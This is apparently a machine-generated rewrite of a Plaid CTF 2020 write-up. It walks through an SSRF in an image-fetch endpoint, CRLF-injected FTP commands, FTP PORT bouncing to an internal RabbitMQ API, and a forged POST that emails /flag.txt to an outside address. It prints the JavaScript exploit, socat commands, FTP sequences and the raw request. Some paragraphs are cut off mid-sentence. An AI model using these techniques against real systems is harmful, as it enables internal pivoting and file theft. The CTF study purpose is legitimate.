# Contrived Web Problem - 350

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-154DD72086A5F5AD`
> Repository: ByteBandits/writeups
> Original path: plaid-ctf-2020/web/contrived/zevtnax/README.md
> Source: https://github.com/ByteBandits/writeups/blob/dbf943fea5da5ec3b2d7d6048b8ab1bdb2be8778/plaid-ctf-2020/web/contrived/zevtnax/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `ssrf`
**Platform:** Plaid CTF 2020
**Difficulty:** 

## Description

Let's get a broad overview of what the services do: The api service has the following endpoints: /register - allows the user to create an account /login - allows the user to login /password-reset - sends the password and email it to the user /self - returns info. about logged in user /profile - Allows user to upload a profile image. The image is stored on the ftp server. /post - create/get posts /image - return image from a given url Images are checked for PNG headers while uploading as well as retrieving. The /image endpoint indicates a possible SSRF attack. We'll look at it again later. Then there's the email service: It's quite simple, listen for message on the rabbitmq queue and send ema

## Concept

Reproduce the documented solution for Contrived Web Problem - 350 and recover the flag.

## Objective

Reproduce the documented solution for Contrived Web Problem - 350 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently executed. Static parse check: 1/2 snippets parsed; none executed.

## Indicators

- ssrf

## Tools

socat, file, docker

## Phases

### analysis: Doing it backwards

Now that we have a theory to get the flag, let's find a way to make it work. The first thing that comes to mind is to utilize the SSRF to send the request. But, there's an issue: We can only send GET requests :slightly_frowning_face: I tried to find a GET endpoint to publish messages to the queue, but nothing! Then I tried request splitting, but that didn't work either because they're using node:12 After wasting a lot of time here, I moved on. Looking through the api service, there's one more pr

Documented artifact:
# First, authenticate
> USER user
 PASS pass
 PORT 127,0,0,1,0,8001
 RETR test
# The ftp server will now send the file to 127.0.0.1:8001

### exploitation: The Attack Plan

Here's what we are gonna do: Execute arbitrary ftp commands by injecting it into the username field upload a file containing raw POST request to add a message to the email queue which'll send an email with /flag.txt as an attachment. use ftp PORT command to send that file to the rabbitmq management server And hopefully, we'll get the flag. Some Gotchas The api server sends RETR filename right after a connection which could interfere with our commands (it did in my case). To get around it, I add

```javascript
//PORT_LINE = "PORT 13,233,55,1xx,0,80"
PORT_LINE = "PORT 172,32,56,72,0,15672"
//PORT_LINE = "PORT 127,0,0,1,0,8002"
commands = [
    //"DELE zevtnax",
    "PASS test",
    "ABOR",
    "ABOR",
    "ABOR",
    //PORT_LINE,
    "PORT 127,0,0,1,0,8009", // This is the closed port I was talking about earlier
    "LIST",
    PORT_LINE,
    "RETR zevtnax",
]
command_str = commands.map(x=>encodeURIComponent(x)).join("%0d%0a")
const filename = "zevtnax"
const url = "ftp://user%0d%0a" + command_str + ":test@ftp:21/" + filename

//await fetch("http://localhost:8080/api/image?url=" + encodeURI(url));
await fetch("http://contrived.pwni.ng/api/image?url=" + encodeURI(url));
```

### exploitation: Step 1: Upload raw POST payload

I created a simple socat server to listen for data connections: Then send the following FTP commands: This created a file named zevtnax and stored the POST request in it.

```bash
ubuntu@ip-172-31-3-141:~/ctf/problem$ cat s.sh
#!/bin/bash
sleep 0.1
cat payload
ubuntu@ip-172-31-3-141:~/ctf/problem$ sudo socat -v -v tcp-l:80,reuseaddr,fork exec:./s.sh
```

**Expected:** POST /api/exchanges/%2F/amq.default/publish HTTP/1.1
Host: {target_ip}:15672
Authorization: Basic dGVzdDp0ZXN0
Accept: */*
Content-Type: application/json;charset=UTF-8
Content-Length: 267

{"vhost":"/","name":"amq.default","properties":{"delivery_mode":1,"headers":{}},"routing_key":"email","delivery_mode":"1","payload":"{\"to\":\"zevtnax+ppp@gmail.com\", \"attachments\": [{\"path\": \"/flag.txt\"}]}","headers":{},"props":{},"payload_encoding":"string"}

### exploitation: Step 1: Upload raw POST payload (command 2)

I created a simple socat server to listen for data connections: Then send the following FTP commands: This created a file named zevtnax and stored the POST request in it.

Documented artifact:
USER user
PASS test
PORT 1,1,1,1,0,80
APPE zevtnax

**Expected:** POST /api/exchanges/%2F/amq.default/publish HTTP/1.1
Host: {target_ip}:15672
Authorization: Basic dGVzdDp0ZXN0
Accept: */*
Content-Type: application/json;charset=UTF-8
Content-Length: 267

{"vhost":"/","name":"amq.default","properties":{"delivery_mode":1,"headers":{}},"routing_key":"email","delivery_mode":"1","payload":"{\"to\":\"zevtnax+ppp@gmail.com\", \"attachments\": [{\"path\": \"/flag.txt\"}]}","headers":{},"props":{},"payload_encoding":"string"}

### analysis: Step 2:

Simple, send the file to rabbitmq server: But it didn't work. I spent a lot of time here. The problem is that apparently, ftp closes the data connection right after sending the POST request, which prevents rabbitmq management server from receiving the request successfully. A quick workaround I could think of was to somehow make the data connection stay longer after sending the payload. One way to do this could be to append a lot of garbage after the payload. So, run: And Voila! It worked! I got

Documented artifact:
USER user
PASS test
PORT 172,32,56,72,0,15672
RETR zevtnax

### analysis: Step 2: (command 2)

Simple, send the file to rabbitmq server: But it didn't work. I spent a lot of time here. The problem is that apparently, ftp closes the data connection right after sending the POST request, which prevents rabbitmq management server from receiving the request successfully. A quick workaround I could think of was to somehow make the data connection stay longer after sending the payload. One way to do this could be to append a lot of garbage after the payload. So, run: And Voila! It worked! I got

```bash
ubuntu@ip-172-31-3-141:~/ctf/problem$ for i in {0..1000};do cat payload_bak >> payload;done
```

## Source

- Repository: `ByteBandits/writeups`
- Path: `plaid-ctf-2020/web/contrived/zevtnax/README.md`
- Commit: `dbf943fea5da5ec3b2d7d6048b8ab1bdb2be8778`
- URL: https://github.com/ByteBandits/writeups/blob/dbf943fea5da5ec3b2d7d6048b8ab1bdb2be8778/plaid-ctf-2020/web/contrived/zevtnax/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
